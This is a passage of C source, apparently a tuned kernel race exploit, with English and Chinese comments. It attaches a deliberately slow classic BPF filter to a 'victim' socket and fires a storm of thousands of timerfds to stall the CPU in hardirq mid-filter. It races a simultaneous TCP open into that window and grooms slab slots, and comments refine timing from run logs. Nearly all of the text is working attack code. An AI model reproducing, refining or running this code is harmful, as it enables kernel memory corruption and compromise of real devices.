	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  1, 0, (uint32_t)'P');
	jump_over_hot = index++;

	remaining = CBPF_HOT_INSNS - 1U;
	for (i = 0; i < DISTINCT_PAY_OFFSETS; i++)
		program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_ABS,
							  0, 0, SKF_AD_OFF +
							  SKF_AD_PAY_OFFSET);
	remaining -= DISTINCT_PAY_OFFSETS;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	remaining--;
	if (x_divs != 0U) {
		program[index++] = filter_instruction(BPF_LDX | BPF_IMM,
						  0, 0, 1);
		remaining--;
		for (i = 0; i < x_divs; i++)
			program[index++] = filter_instruction(
				BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
		remaining -= x_divs;
	}
	for (i = 0; i < remaining; i++)
		program[index++] = filter_instruction(BPF_ALU | BPF_MOD | BPF_K,
							  0, 0, UINT32_MAX);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 16);
	program[index++] = filter_instruction(BPF_RET | BPF_A, 0, 0, 0);

	classifier = index;
	if (classifier <= jump_over_hot + 1U ||
	    classifier - jump_over_hot - 1U > UINT32_MAX)
		goto malformed;
	program[jump_over_hot] = filter_instruction(BPF_JMP | BPF_JA, 0, 0,
		(uint32_t)(classifier - jump_over_hot - 1U));
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  0, 1, (uint32_t)'L');
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	if (index != BPF_MAXINSNS)
		goto malformed;
	return program;

malformed:
	free(program);
	errno = EINVAL;
	return NULL;
}

static int distinct_make_victim(const struct sock_filter *filter,
				uint16_t port,
				struct sockaddr_in6 *bound_address)
{
	struct sockaddr_in6 address;
	socklen_t length = sizeof(*bound_address);
	int fd;
	int saved;
	int one = 1;
	int zero = 0;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		saved = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = htons(port);
	address.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(fd, 16) != 0) {
		saved = errno;
		goto failure;
	}
	saved = attach_hot_filter(fd, filter);
	if (saved != 0)
		goto failure;
	if (getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		saved = errno;
		goto failure;
	}
	bound_address->sin6_addr = in6addr_loopback;
	return fd;

failure:
	close(fd);
	return -saved;
}

static int distinct_make_q(uint16_t port,
			   struct sockaddr_in6 *bound_address)
{
	socklen_t length = sizeof(*bound_address);
	int fd;
	int one = 1;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	/* Q sends two segments back to back (L then V).  While the victim is
	 * paused by the storm the loopback handshake cannot complete, so Q is
	 * still in SYN_SENT with L queued as unsent bytes; with the default
	 * TCP_NOTSENT_LOWAT the second (V) send then returns EAGAIN and the
	 * attempt dies as "unsampled" (1.73: 28/32 in Stage B, 26/28 in
	 * Stage C, all of them with the storm actually holding old).  Give
	 * the socket a big notsent window and send buffer so both segments
	 * are always queued. */
	{
		int lowat = 0x7fffffff;
		int sndbuf = 1 << 20;

		(void)setsockopt(fd, IPPROTO_TCP, TCP_NOTSENT_LOWAT,
				 &lowat, sizeof(lowat));
		(void)setsockopt(fd, SOL_SOCKET, SO_SNDBUF,
				 &sndbuf, sizeof(sndbuf));
	}
	memset(bound_address, 0, sizeof(*bound_address));
	bound_address->sin6_family = AF_INET6;
	bound_address->sin6_port = htons(port);
	bound_address->sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)bound_address,
		 sizeof(*bound_address)) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

static void distinct_old_init(struct distinct_old_arg *argument,
			      uint16_t port, int cpu)
{
	memset(argument, 0, sizeof(*argument));
	atomic_init(&argument->ready, 0);
	atomic_init(&argument->go, 0);
	atomic_init(&argument->cancel, 0);
	atomic_init(&argument->armed, 0);
	atomic_init(&argument->done, 0);
	atomic_init(&argument->error, 0);
	atomic_init(&argument->storm_armed, 0);
	__atomic_store_n(&argument->storm_expire_ns, 0, __ATOMIC_RELAXED);
	atomic_init(&argument->mb_start, 0);
	atomic_init(&argument->mb_count, 0);
	atomic_init(&argument->mp_count, 0);
	atomic_init(&argument->mb_helper_ready, 0);
	atomic_init(&argument->mb_helper_error, 0);
	atomic_init(&argument->mb_stop, 0);
	argument->port = port;
	argument->cpu = cpu;
	argument->fd = -1;
}

/* Application-domain timing amplifier: arm a large pool of timerfds on the
 * old CPU so their simultaneous hrtimer expiry stalls that CPU in hardirq
 * long enough for the V/Q connection to handshake while the classic BPF
 * socket filter is paused mid-execution. */
static int *g_storm_fds;
static unsigned int g_storm_count;
static bool g_storm_enabled;
static uint64_t g_storm_lead_ns = UINT64_C(15000000);
static uint64_t g_storm_send_before_ns = UINT64_C(80000);
/* Previous timerfd_settime arming duration.  Re-arming thousands of timerfds
 * takes 15-55 ms under load, which can exceed the old fixed 15 ms lead and
 * let the storm expire before old sends P; size the lead from the measured
 * setup cost and keep a retry loop when a loaded setup still overruns it. */
static uint64_t g_storm_setup_ns;
/* Diagnostic: how many aim retries the old thread needed (each retry
 * re-arms the storm and pays another full lead). */
static unsigned int g_storm_rearm;
/* Diagnostics: storm aim loop gave up (storm fired at the wrong time), and
 * whether the old send was actually paused by the storm (old_ns >= 0.5 ms). */
static unsigned int g_storm_timing_fail;
static unsigned int g_attempt_old_held;
static unsigned int g_attempt_old_short;
/* Per-attempt send-before override (sweeps around STORM_SEND_BEFORE_US so
 * loaded-CPU path-length variation still lands the storm inside the old
 * packet's BPF processing window). */
static uint64_t g_storm_attempt_send_before_ns;
/* Adaptive offset on send_before.  A "short" attempt (old's send finished in
 * < 500 us) proves the storm fired after the old send had already returned,
 * so the next attempt fires the storm earlier.  Wins at the base value never
 * move it and the bias is kept across stages (stage C has the fastest send
 * path and needs the smallest send_before). */
static int g_storm_sb_bias_ns;
/* The qslot probe is split into two phases so TCP ACK latency can never push
 * its release past the race target: arm all 512 guards early (well before
 * target), then after lane->go drains the final 32 guards that open the
 * active slab slots.  QSLOT_ARM_WINDOW_NS is how early the arm starts. */
#define QSLOT_ARM_WINDOW_NS UINT64_C(65000000)
#define QSLOT_ARM_WINDOW_MIN_NS UINT64_C(4500000)
/* 1.94: 初值 20ms 是 1.93 之前 65ms 定长窗口留下的老值，进程里第一次
 * QSLOT_PROBE 实测 dur_us=3262 budget_us=20000 to_target_us=-16737
 * → 第一次 attempt 白等 16.7ms。初值直接给 6.5ms，第一次 probe 的实测
 * 值会立刻把窗口自适应到真实长度（4.6*1.125+0.8 ≈ 6.0ms）。 */
#define QSLOT_ARM_WINDOW_INIT_NS UINT64_C(6500000)
/* Effective head-room for the qslot arm.  The fixed 65 ms window was sized for
 * the worst arm spike ever measured (55 ms) while a normal arm of the 512
 * probe guards takes 5-20 ms, so ~50 ms per attempt was pure idle waiting
 * (62 attempts in a full run).  The arm duration is measured on every probe
 * and the window follows it: grow immediately on a late/slow arm, shrink in
 * halvings when the arm is fast. */
static uint64_t g_qslot_window_ns = QSLOT_ARM_WINDOW_INIT_NS;
static uint64_t g_qslot_dur_ring[4];
static unsigned int g_qslot_dur_pos;

static void qslot_window_note(uint64_t dur_ns, bool late)
{
	uint64_t maxd = dur_ns;
	uint64_t typ;
	uint64_t w;
	unsigned int i;
	uint64_t ring[4];

	g_qslot_dur_ring[g_qslot_dur_pos++ & 3U] = dur_ns;
	for (i = 0; i < 4U; i++) {
		if (g_qslot_dur_ring[i] > maxd)
			maxd = g_qslot_dur_ring[i];
		ring[i] = g_qslot_dur_ring[i];
	}
	/* 1.95: 取「第二大」而不是「最大」当作这次的典型值。1.95 日志里探针
	 * dur 出现单个尖峰（3537 / 8544 / 4567 / 15472 / 10152us），用 max 会把
	 * 窗口一次顶到 14.6ms，接下来 4 个 attempt 的 arm_us 全被拖成
	 * 19~38ms（arm 里含整段 lead 空等）。4 个采样取第二大，单个尖峰
	 * 顶不动；真的持续变慢会被后续采样带上去，late 分支仍按 max+5ms 兜底。 */
	for (i = 0; i < 4U; i++) {
		unsigned int j;

		for (j = i + 1U; j < 4U; j++) {
			if (ring[j] < ring[i]) {
				uint64_t t = ring[i];

				ring[i] = ring[j];
				ring[j] = t;
			}
		}
	}
	typ = ring[2];
	w = typ + typ / 8U +
		(late ? UINT64_C(5000000) : UINT64_C(800000));
	if (late)
		w = maxd + maxd / 8U + UINT64_C(5000000);
	/* 1.93: 快路径的固定余量 2ms -> 1ms（探针实测 3.5~4.5ms，
	 * 4.5*1.25+1=6.6ms 窗口已够；late 仍给 5ms 兜底）。
	 * 1.94: 系数 1.25 -> 1.125、余量 1ms -> 0.8ms：1.92/1.93 日志里
	 * 探针 dur 3.0~4.6ms、窗口 6746us 时 to_target_us 还有 -1402~-3702
	 * （即每次 arm 提前 1.4~3.7ms 就干完了，剩下全是空等）。窗口缩到
	 * 4.6*1.125+0.8 = 5.98ms，9 次 attempt 共省 ~12ms；late 仍按
	 * 4 次最大值重算并 +5ms 兜底，out-of-window 会被 QSLOT_PROBE 的
	 * to_target_us 打出来。 */
	w = maxd + maxd / 8U +
		(late ? UINT64_C(5000000) : UINT64_C(800000));
	if (w < QSLOT_ARM_WINDOW_MIN_NS)
		w = QSLOT_ARM_WINDOW_MIN_NS;
	if (w > QSLOT_ARM_WINDOW_NS)
		w = QSLOT_ARM_WINDOW_NS;
	g_qslot_window_ns = w;
}
/* Head-room above the qslot window inside one attempt's storm lead.  The lead
 * is est(arm) + send_before + window + slack; only the slack is dead waiting:
 * it exists so the q_lane thread (200 us poll on storm_expire_ns) can reach
 * start_at = target - window.  It used to be 15 ms (margin 80 ms); 6 ms is
 * plenty for a 200 us poll and keeps the same 5 ms tolerance for an arm that
 * runs longer than the last measured one (reserve = window + 1 ms).
 * 1.94: slack 1.5ms -> 0.8ms。q_lane 线程等的是 storm_expire_ns 的 200us
 * 轮询，0.8ms 仍是它的 4 倍；这一项每次都整段白等（lead = est + send_before
 * + window + slack），9 次 attempt 再省 ~6ms。 */
#define QSLOT_LEAD_SLACK_NS UINT64_C(800000)
#define QSLOT_ARM_RESERVE_NS UINT64_C(1000000)
static uint64_t g_qslot_target_ns;
static uint64_t g_qslot_arm_ns;
/* Both lanes must enter connect() together (simultaneous open): whichever
 * side pushes its SYN first hits a peer socket that is still TCP_CLOSE
 * (bound, neither listening nor connecting) and the kernel answers with
 * RST, killing the attempt.  The q lane drains its 32 release guards right
 * after lane->go and only then connects, so the v lane waits for that drain
 * (bounded) instead of racing ahead of Q.  1.74: with the release hook in
 * the path Q connected 30-300 us after V and 31/32 Stage B attempts died
 * with EPIPE on the Q side (ev=-1/32, l_done false). */
static atomic_int g_dual_release_done;
/* Set by the main thread right after connect(AF_UNSPEC) (the morph).  The
 * lanes are woken before the morph delay so the q-lane guard drain overlaps
 * with it and both lanes leave for connect() the instant the morph is done. */
static atomic_int g_dual_morph_done;
static uint64_t g_qslot_drain_ns;
static uint64_t g_qslot_last_dur_ns;

/*
 * Run the slot-probe callback from the pinned q_lane sender thread just
 * before the race timing point.  The old thread publishes storm_expire_ns
 * as soon as its timerfds are armed, about 15 ms before the target send time.
 * Starting the probe budget nanoseconds before target makes it finish close
 * to target/main go, shrinking the window in which unrelated background
 * TCP allocations on q_cpu could steal free slots in the controlled slab.
 */
static int distinct_qslot_timed_probe(struct distinct_dual_lane *lane)
{
	uint64_t deadline;
	uint64_t expire = 0;
	unsigned int spins = 0;
	int pass;

	if (!lane->sender || distinct_dual_qslot_hook == NULL)
		return 0;
	if (!g_storm_enabled || lane->old == NULL)
		return distinct_dual_qslot_hook();
	deadline = monotonic_ns() + UINT64_C(2000000000);
	for (;;) {
		struct timespec poll_ts = { .tv_sec = 0, .tv_nsec = 200000 };

		expire = __atomic_load_n(&lane->old->storm_expire_ns,
					 __ATOMIC_ACQUIRE);
		if (expire != 0)
			break;
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 ||
		    stopping())
			return ECANCELED;
		if (atomic_load_explicit(&lane->go,
					 memory_order_acquire) != 0 ||
		    atomic_load_explicit(&lane->old->error,
					 memory_order_acquire) != 0 ||
		    atomic_load_explicit(&lane->old->armed,
					 memory_order_acquire) != 0 ||
		    monotonic_ns() >= deadline)
			return distinct_dual_qslot_hook();
		/* COOL_MS plus the old thread's timerfd arm can take up to
		 * ~150 ms before storm_expire_ns is published; poll at 200 us
		 * instead of spinning on q_cpu. */
		(void)nanosleep(&poll_ts, NULL);
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0 ||
	    stopping())
		return ECANCELED;
	for (pass = 0; pass < 2; pass++) {
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		uint64_t target = expire > send_before ?
			expire - send_before : 0;
		uint64_t start_at = target > g_qslot_window_ns ?
			target - g_qslot_window_ns : 0;
		uint64_t now = monotonic_ns();
		uint64_t cur;
		uint64_t t1;
		uint64_t arm_ns;
		int err;

		while (now < start_at) {
			if (atomic_load_explicit(&lane->cancel,
						 memory_order_acquire) != 0 ||
			    stopping())
				return ECANCELED;
			if (atomic_load_explicit(&lane->go,
						 memory_order_acquire) != 0)
				break;
			cur = __atomic_load_n(&lane->old->storm_expire_ns,
					      __ATOMIC_ACQUIRE);
			if (cur != 0 && cur != expire) {
				expire = cur;
				break;
			}
			if (start_at > now + UINT64_C(1000000)) {
				uint64_t wake =
					start_at - UINT64_C(1000000);
				struct timespec ts;

				ts.tv_sec = (time_t)(wake /
						     UINT64_C(1000000000));
				ts.tv_nsec = (long)(wake %
						    UINT64_C(1000000000));
				while (clock_nanosleep(CLOCK_MONOTONIC,
						       TIMER_ABSTIME, &ts,
						       NULL) != 0 &&
				       errno == EINTR) {
					if (atomic_load_explicit(
						    &lane->cancel,
						    memory_order_acquire) != 0 ||
					    stopping())
						return ECANCELED;
				}
			} else {
				cpu_relax_local();
				if ((++spins & 0xffU) == 0U)
					sched_yield();
			}
			now = monotonic_ns();
		}
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 ||
		    stopping())
			return ECANCELED;
		if (atomic_load_explicit(&lane->go,
					 memory_order_acquire) != 0)
			break;
		cur = __atomic_load_n(&lane->old->storm_expire_ns,
				      __ATOMIC_ACQUIRE);
		if (cur != 0 && cur != expire) {
			expire = cur;
			continue;
		}
		target = expire > send_before ? expire - send_before : 0;
		start_at = target > g_qslot_window_ns ?
			target - g_qslot_window_ns : 0;
		if (monotonic_ns() < start_at)
			continue;
		__atomic_store_n(&g_qslot_target_ns, target,
				 __ATOMIC_RELEASE);
		err = distinct_dual_qslot_hook();
		t1 = monotonic_ns();
		arm_ns = __atomic_load_n(&g_qslot_arm_ns, __ATOMIC_ACQUIRE);
		__atomic_store_n(&g_qslot_last_dur_ns, arm_ns,
				 __ATOMIC_RELAXED);
		if (err != 0)
			return err;
		{
			/* est_us: how long the 6000-timerfd storm arm took on
			 * the old thread (that time is charged to every
			 * attempt's lead); period_us: wall gap between this
			 * probe and the previous one (= post-attempt work +
			 * arm + lead).  Diagnostic only. */
			static uint64_t prev_t1;
			uint64_t period_us = prev_t1 != 0 ?
				(t1 - prev_t1) / 1000U : 0;

			prev_t1 = t1;
			fprintf(stderr,
				"QSLOT_PROBE dur_us=%llu budget_us=%llu to_target_us=%lld est_us=%llu period_us=%llu cpu=%d\n",
				(unsigned long long)(arm_ns / 1000U),
				(unsigned long long)(g_qslot_window_ns / 1000U),
				(long long)((int64_t)t1 - (int64_t)target) / 1000,
				(unsigned long long)(g_storm_setup_ns / 1000U),
				(unsigned long long)period_us,
				sched_getcpu());
		}
		cur = __atomic_load_n(&lane->old->storm_expire_ns,
				      __ATOMIC_ACQUIRE);
		if (cur != 0 && cur != expire && pass == 0) {
			expire = cur;
			continue;
		}
		qslot_window_note(arm_ns, t1 > target);
		return 0;
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0 ||
	    stopping())
		return ECANCELED;
	{
		int err;
		uint64_t arm_ns;

		__atomic_store_n(&g_qslot_target_ns, 0, __ATOMIC_RELEASE);
		err = distinct_dual_qslot_hook();
		if (err != 0)
			return err;
		arm_ns = __atomic_load_n(&g_qslot_arm_ns, __ATOMIC_ACQUIRE);
		__atomic_store_n(&g_qslot_last_dur_ns, arm_ns,
				 __ATOMIC_RELAXED);
		fprintf(stderr,
			"QSLOT_PROBE dur_us=%llu budget_us=%llu to_target_us=na cpu=%d\n",
			(unsigned long long)(arm_ns / 1000U),
			(unsigned long long)(g_qslot_window_ns / 1000U),
			sched_getcpu());
		qslot_window_note(arm_ns, false);
	}
	return 0;
}

static void distinct_storm_prepare(void)
{
	unsigned long wanted = 6000UL;
	const char *e;
	unsigned int made = 0;

	if (g_storm_fds != NULL)
		return;
	e = getenv("STORM_TIMERS");
	if (e != NULL)
		wanted = strtoul(e, NULL, 0);
	if (wanted == 0UL) {
		g_storm_enabled = false;
		fprintf(stderr, "STORM_PREPARE disabled\n");
		return;
	}
	e = getenv("STORM_LEAD_US");
	if (e != NULL && strtoul(e, NULL, 0) != 0UL)
		g_storm_lead_ns = strtoull(e, NULL, 0) * UINT64_C(1000);
	e = getenv("STORM_SEND_BEFORE_US");
	if (e != NULL)
		g_storm_send_before_ns = strtoull(e, NULL, 0) * UINT64_C(1000);
	if (wanted > 60000UL)
		wanted = 60000UL;
	g_storm_fds = calloc(wanted, sizeof(int));
	if (g_storm_fds == NULL) {
		g_storm_enabled = false;
		fprintf(stderr, "STORM_PREPARE calloc_failed\n");
		return;
	}
	for (; made < wanted; made++) {
		int fd = timerfd_create(CLOCK_MONOTONIC, 0);

		if (fd < 0)
			break;
		g_storm_fds[made] = fd;
	}
	g_storm_count = made;
	g_storm_enabled = made >= 100U;
	if (g_storm_enabled) {
		/* Measure one full arm/disarm cycle up front: the first
		 * attempt otherwise falls back to the 100 ms "unknown
		 * setup" lead (est == 0), which was the single biggest
		 * phase of StageA attempt 1. */
		struct itimerspec its;
		uint64_t far = monotonic_ns() +
			UINT64_C(60000000000);
		uint64_t t0;
		uint64_t t1;
		unsigned int i;

		memset(&its, 0, sizeof(its));
		its.it_value.tv_sec =
			(time_t)(far / UINT64_C(1000000000));
		its.it_value.tv_nsec =
			(long)(far % UINT64_C(1000000000));
		t0 = monotonic_ns();
		for (i = 0; i < g_storm_count; i++)
			(void)timerfd_settime(g_storm_fds[i],
					      TFD_TIMER_ABSTIME, &its,
					      NULL);
		t1 = monotonic_ns();
		memset(&its, 0, sizeof(its));
		for (i = 0; i < g_storm_count; i++)
			(void)timerfd_settime(g_storm_fds[i],
					      TFD_TIMER_ABSTIME, &its,
					      NULL);
		g_storm_setup_ns = t1 > t0 ? t1 - t0 : 0;
		fprintf(stderr, "STORM_SETUP est_us=%llu\n",
			(unsigned long long)(g_storm_setup_ns / 1000U));
	}
	fprintf(stderr, "STORM_PREPARE requested=%lu made=%u lead_us=%llu send_before_us=%llu enabled=%d\n",
		wanted, made,
		(unsigned long long)(g_storm_lead_ns / 1000ULL),
		(unsigned long long)(g_storm_send_before_ns / 1000ULL),
		g_storm_enabled ? 1 : 0);
}

static void distinct_storm_cleanup(void)
{
	unsigned int i;

	if (g_storm_fds == NULL)
		return;
	for (i = 0; i < g_storm_count; i++)
		if (g_storm_fds[i] >= 0)
			(void)close(g_storm_fds[i]);
	free(g_storm_fds);
	g_storm_fds = NULL;
	g_storm_count = 0;
	g_storm_enabled = false;
}

static void *distinct_old_thread(void *opaque)
{
	struct distinct_old_arg *argument = opaque;
	struct sockaddr_in6 address;
	int error_number;

	(void)pthread_setname_np(pthread_self(), "distinct-old");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto failure;
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_addr = in6addr_loopback;
	address.sin6_port = htons(argument->port);
	argument->fd = socket(AF_INET6,
			      SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (argument->fd < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(argument->fd, IPPROTO_TCP,
					  TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	if (lab_old_payload != NULL) {
		int old_sndbuf = 8 * 1024 * 1024;
		(void)setsockopt(argument->fd, SOL_SOCKET, SO_SNDBUF,
				 &old_sndbuf, sizeof(old_sndbuf));
	}
	error_number = connect_until(argument->fd, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	/* Keep the process CFS nice -20: the old thread must not be
	 * preempted during the timer-storm lead window on a loaded device
	 * (and stays bounded CFS, never SCHED_FIFO). */
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	while (atomic_load_explicit(&argument->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&argument->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			error_number = ECANCELED;
			goto failure;
		}
		(void)distinct_futex_wait(&argument->go, 0);
	}
	if (atomic_load_explicit(&argument->cancel,
				 memory_order_acquire) != 0) {
		error_number = ECANCELED;
		goto failure;
	}
	if (g_storm_enabled) {
		struct itimerspec its;
		uint64_t expire = 0;
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		unsigned int storm_index;
		int timing_try;

		for (timing_try = 0; timing_try < 4; timing_try++) {
			uint64_t target;
			uint64_t reserve = distinct_dual_qslot_hook != NULL ?
				g_qslot_window_ns + QSLOT_ARM_RESERVE_NS :
				UINT64_C(1000000);
			int arm_try;

			for (arm_try = 0; arm_try < 4; arm_try++) {
				uint64_t est = g_storm_setup_ns;
				uint64_t margin = send_before +
					(distinct_dual_qslot_hook != NULL ?
					 g_qslot_window_ns +
					 QSLOT_ARM_RESERVE_NS +
					 QSLOT_LEAD_SLACK_NS :
					 UINT64_C(6000000));
				/* 1.99: arm 循环后的「这次 arm 还赶得上」判据是
					 * now + send_before + reserve < expire，其中
					 * reserve = window + QSLOT_ARM_RESERVE_NS。原式
					 * need 只含 window+slack（不含 RESERVE），
					 * 5ms + 6.5 + 0.8 + 0.15 = 12.45ms 的 lead 与
					 * 「12.65ms 才够」差 0.2ms → 内层 arm_try 必失败，
					 * 每次 attempt 白重打 4 轮 6000 timerfd（1.98 日志
					 * 里 arm_us 22→39ms，rearm=0 就是这么来的）。
					 * 把 RESERVE 并进 need，一次 arm 就过：
					 * arm 5ms + 等到 target ≈ 13.45ms。 */
				uint64_t need = est != 0 ?
					est + margin :
					UINT64_C(100000000);
				uint64_t lead = g_storm_lead_ns;
				uint64_t arm_start, setup;

				if (lead < need)
					lead = need;
				expire = monotonic_ns() + lead;
				memset(&its, 0, sizeof(its));
				its.it_value.tv_sec =
					(time_t)(expire /
						 UINT64_C(1000000000));
				its.it_value.tv_nsec =
					(long)(expire %
					       UINT64_C(1000000000));
				arm_start = monotonic_ns();
				for (storm_index = 0;
				     storm_index < g_storm_count;
				     storm_index++)
					(void)timerfd_settime(
						g_storm_fds[storm_index],
						TFD_TIMER_ABSTIME, &its, NULL);
				setup = monotonic_ns() - arm_start;
				g_storm_setup_ns = setup;
				if (monotonic_ns() + send_before + reserve <
				    expire)
					break;
			}
			__atomic_store_n(&argument->storm_expire_ns, expire,
					 __ATOMIC_RELEASE);
			target = expire > send_before ?
				expire - send_before : 0;
			{
				uint64_t now = monotonic_ns();

				if (target > now + UINT64_C(10000000)) {
					uint64_t wake =
						target - UINT64_C(10000000);
					struct timespec ts;

					ts.tv_sec = (time_t)(wake /
						UINT64_C(1000000000));
					ts.tv_nsec = (long)(wake %
						UINT64_C(1000000000));
					while (clock_nanosleep(
							CLOCK_MONOTONIC,
							TIMER_ABSTIME, &ts,
							NULL) != 0 &&
					       errno == EINTR) {
						if (atomic_load_explicit(
							    &argument->cancel,
							    memory_order_acquire) != 0 ||
						    stopping()) {
							error_number =
								ECANCELED;
							goto failure;
						}
					}
				}
			}
			while (monotonic_ns() < target) {
				if (atomic_load_explicit(
					    &argument->cancel,
					    memory_order_acquire) != 0 ||
				    stopping()) {
					error_number = ECANCELED;
					goto failure;
				}
				cpu_relax_local();
			}
			/* The storm expiry is anchored to target, so the send
			 * syscall must start within a few microseconds of it.
			 * If the old thread was delayed (busy CPU / hardirq),
			 * send_before would elapse before the filter hot path
			 * and the storm would fire too early; re-arm and retry
			 * instead of accepting a late send. */
			{
				uint64_t started = monotonic_ns();

				if (started <= target + UINT64_C(10000) &&
				    started + UINT64_C(20000) <= expire)
					break;
			}
			__atomic_fetch_add(&g_storm_rearm, 1U,
					   __ATOMIC_RELAXED);
		}
		/* Diagnostic: the aim loop gives up after 4 tries and the storm
		 * then fires at a wrong time (usually already in the past →
		 * the old send is not paused → pi_miss late). */
		if (timing_try >= 4)
			__atomic_fetch_add(&g_storm_timing_fail, 1U,
					   __ATOMIC_RELAXED);
		atomic_store_explicit(&argument->storm_armed, 1,
				      memory_order_release);
	}
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	if (lab_old_delay_us != 0U)
		busy_wait_us(lab_old_delay_us);
	argument->send_start_ns = monotonic_ns();
	error_number = send_once(argument->fd,
				 lab_old_payload != NULL ?
					 (const void *)lab_old_payload :
					 (const void *)"P",
				 lab_old_payload != NULL ?
					 lab_old_payload_len : 1U);
	argument->send_end_ns = monotonic_ns();
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;

failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->storm_armed, 1, memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;
}

#ifdef PHONE_CHILD_OLD
#ifndef MEMBARRIER_CMD_PRIVATE_EXPEDITED
#define MEMBARRIER_CMD_PRIVATE_EXPEDITED (1 << 3)
#define MEMBARRIER_CMD_REGISTER_PRIVATE_EXPEDITED (1 << 4)
#endif

#ifdef PHONE_MEMBARRIER
struct distinct_mb_arg {
	struct distinct_old_arg *argument;
	int cpu;
};

static void *distinct_old_mb_worker(void *opaque)
{
	struct distinct_mb_arg *mb = opaque;
	struct distinct_old_arg *argument = mb->argument;
	cpu_set_t set;

	atomic_fetch_add_explicit(&argument->mb_helper_ready, 1,
				  memory_order_release);
	CPU_ZERO(&set);
	CPU_SET(mb->cpu, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
	while (!atomic_load_explicit(&argument->mb_start,
				     memory_order_acquire) &&
	       !atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		cpu_relax_local();
	if (atomic_load_explicit(&argument->mb_stop, memory_order_acquire))
		return NULL;
	while (!atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		if (syscall(SYS_membarrier,
			    MEMBARRIER_CMD_PRIVATE_EXPEDITED, 0, 0) == 0)
			atomic_fetch_add_explicit(&argument->mb_count, 1,
						  memory_order_relaxed);
	return NULL;
}
#endif

#ifdef PHONE_MPROTECT
struct distinct_mp_arg {
	struct distinct_old_arg *argument;
	int cpu;
	void *page;
	size_t length;
};

static void *distinct_old_mp_worker(void *opaque)
{
	struct distinct_mp_arg *mp = opaque;
	struct distinct_old_arg *argument = mp->argument;
	cpu_set_t set;
	int prot = PROT_READ;

	CPU_ZERO(&set);
	CPU_SET(mp->cpu, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
	for (size_t offset = 0; offset < mp->length; offset += 4096U)
		((volatile unsigned char *)mp->page)[offset] = 1U;
	atomic_fetch_add_explicit(&argument->mb_helper_ready, 1,
				  memory_order_release);
	while (!atomic_load_explicit(&argument->mb_start,
				     memory_order_acquire) &&
	       !atomic_load_explicit(&argument->mb_stop,
